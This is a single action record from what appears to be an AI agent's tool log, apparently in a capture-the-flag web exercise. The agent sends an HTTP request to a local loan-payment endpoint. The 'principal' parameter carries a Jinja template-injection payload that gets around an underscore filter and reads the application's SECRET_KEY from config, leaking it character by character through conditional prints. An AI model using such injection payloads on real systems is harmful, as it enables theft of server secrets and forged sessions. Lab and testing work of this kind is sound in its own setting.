# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; digit 2 or 3 present means underscore in value ('your_secret'); digit 1 means 'yoursecret' no underscore; digit 5 distinguishes rs(yoursecret) vs r_(your_secret)","directly_call_identifier":"secret_key_underscore_or_yoursecret","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'yoursecret'%}{%print(1)%}{%endif%}{%if v == 'your' ~ ('%c' % 95) ~ 'secret'%}{%print(2)%}{%endif%}{%if ('%c' % 95) in v%}{%print(3)%}{%endif%}{%if ('%c' % 95) ~ 'sec' in v%}{%print(4)%}{%endif%}{%if 'rs' in v%}{%print(5)%}{%endif%}{%if 'ty' in v%}{%print(6)%}{%endif%}{%if 'yo' in v%}{%print(7)%}{%endif%}{%if 'our' in v%}{%print(8)%}{%endif%}{%if 'ret' in v%}{%print(9)%}{%endif%}{%if 'et' in v%}{%print(0)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

